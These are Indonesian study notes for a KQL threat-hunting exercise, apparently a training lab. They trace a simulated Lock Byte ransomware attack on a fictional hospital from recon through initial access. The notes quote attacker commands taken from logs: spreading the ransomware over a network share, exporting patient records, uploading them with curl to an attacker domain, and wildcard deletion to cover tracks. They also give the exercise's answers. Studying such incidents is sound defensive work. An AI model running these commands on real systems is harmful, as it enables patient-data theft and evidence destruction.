# Notes - Section 1: Crypto - but the bad kind

## Schema tables
Sama kayak di [KQL 101](../../kql-101-introduction-to-kusto-query-language/section-1-tables-ladders-and-data/notes.md) — database JoJo's Hospital:
- `AuthenticationEvents` — timestamp, hostname, src_ip, user_agent, username, result, password_hash, description
- `Email` — timestamp, sender, reply_to, recipient, subject, verdict, link
- `Employees` — hire_date, name, user_agent, ip_addr, email_addr, company_domain, username, role, hostname
- `FileCreationEvents` — timestamp, hostname, username, sha256, path, filename, process_name
- `InboundNetworkEvents` — timestamp, method, src_ip, user_agent, url, status_code
- `NetworkFlow` — timestamp, src_ip, src_port, dest_ip, dest_port, protocol, bytes
- `OutboundNetworkEvents` — timestamp, method, src_ip, user_agent, url
- `PassiveDns` — timestamp, ip, domain
- `ProcessEvents` — timestamp, parent_process_name, parent_process_hash, process_commandline, process_name, process_hash, hostname, username
- `SecurityAlerts` — timestamp, alert_type, severity, description, indicators (dynamic)

## Fakta penting dari narasi
- Serangan ransomware oleh kelompok **Lock Byte** terhadap Jojo's Hospital — enkripsi file kritis, minta tebusan.
- Lokasi: Lexington, Kentucky.
- Ransom note (video) kasih batas waktu **72 jam** buat bayar tebusan.
- Slogan Lock Byte: "We spend your money, so you don't have to."
- Selain minta tebusan ke rumah sakit, Lock Byte juga ngirim email ancaman langsung ke pasien — minta bayar **10.000** atau data pribadinya disebarin.
- Data pasien yang diancem bakal dirilis: health history, medical information, dan **social security number**.
- File terenkripsi ditandai ekstensi `.encrypted` di `FileCreationEvents` (field `filename`) — total 6420 file.
- 321 unique hostname kena file encryption (hampir seluruh 321 employee kena, scope serangan luas banget).
- Ransom note file: `We_Have_Your_Data_Pay_Up.txt`, sha256 = `97c348e95c8a8aeb8808f76434d73a92bbcb6b4586788365762b22624990b018`, path = `C:\Users\andavis\Documents\We_Have_Your_Data_Pay_Up.txt` (username `andavis`), cuma muncul di **1 host**.
- Hostname tempat ransom note ketemu: **AMFB-MACHINE** — kandidat titik awal (patient zero) buat investigasi lanjutan.
- Pemilik hostname AMFB-MACHINE: **Anthony Davis** (username kemungkinan `andavis`, cocok sama path ransom note di Q9).
- Window waktu investigasi serangan: `2024-06-17` s/d `2024-06-18`. Di rentang ini, AMFB-MACHINE punya 14 `ProcessEvents`.
- Command mencurigakan (13:35:12 UTC, parent `cmd.exe`): `copy C:\Users\andavis\Downloads\lockbyte_ransomer.exe \\jojos-hospital.org\shared\spread_ransomware.exe` — Anthony copy file ransomware (`lockbyte_ransomer.exe`) dari Downloads ke network share `\\jojos-hospital.org\shared\` dengan nama disamarkan jadi `spread_ransomware.exe`. Ini kemungkinan titik penyebaran ransomware ke host lain lewat shared folder.
- Command exfiltration (14:23:25 UTC, parent `cmd.exe`): `patient_data_exporter.exe /export C:\Users\andavis\Documents\patient_data_1.zip /source \\jojos-hospital-server\important_data\patient_records` — attacker export data pasien dari network share `important_data\patient_records` ke zip lokal (`patient_data_1.zip`) sebelum ransomware-nya jalan (data exfiltration mendahului encryption — pola double extortion).
- Attacker nyuri data ke total **3 zip file**:
  - `patient_data_1.zip` ← `\\jojos-hospital-server\important_data\patient_records`
  - `patient_data_2.zip` ← `\\jojos-hospital-server\important_data\archive\patient-records`
  - `patient_data_3.zip` ← `\\jojos-hospital-server\important_data\old-patient-data`
- Ketiga zip di-upload pakai `curl -T <file> https://secure-health-access.com/upload/<file>` (17:18-17:32 UTC) — domain C2/exfil attacker: **secure-health-access.com**.
- Jejak dihapus pakai `cmd.exe /c del C:\Users\andavis\Documents\patient_data_*.zip` (anti-forensic/cleanup, pakai wildcard biar sekali hapus ketiga zip).
- `patient_data_exporter.exe` bukan tool resmi rumah sakit — ternyata di-download dari domain yang sama kayak domain exfiltration: **secure-health-access.com** (domain ini dipake attacker buat hosting tool jahat sekaligus nampung data curian).
- `patient_data_exporter.exe` di-download jam **2024-06-17 14:22:29+00:00** — ~1 menit sebelum dieksekusi (14:23:25 UTC, lihat Q16), download-lalu-eksekusi cepet banget.
- Domain `secure-health-access.com` resolve ke 2 distinct IP: `203.0.113.1` dan `203.0.113.2` (dari `PassiveDns`) — pivot point buat cari infrastruktur attacker lainnya.
- Pivot ke-2 IP itu ketemu domain tambahan punya attacker: **emr-help.net** (infrastruktur attacker gak cuma 1 domain).
- IP attacker (`203.0.113.1`, `203.0.113.2`) bikin **37 request** ke `InboundNetworkEvents` (website rumah sakit) — indikasi reconnaissance sebelum serangan utama.
- Salah satu URL recon attacker mengandung kata "bypass" — attacker riset cara bypass **security** di JoJo's Hospital.
- Web request pertama attacker yang nyebut "patient" (recon awal): `https://jojoshospital.org/search=JoJo%27s+Hospital+patient+records` — attacker nyari tau soal patient records dari awal.
- **TEMUAN PENTING:** Attacker (IP `203.0.113.1`) berhasil login (`Successful Login`) ke akun **andavis / Anthony Davis** di `MAIL-SERVER01` jam **2024-05-20 00:00:00+00:00** — ini ~4 minggu SEBELUM ransomware dieksekusi (17 Juni). Kemungkinan besar ini initial access point / akar masalahnya, bukan cuma Anthony yang "kena duluan" pas ransomware jalan.
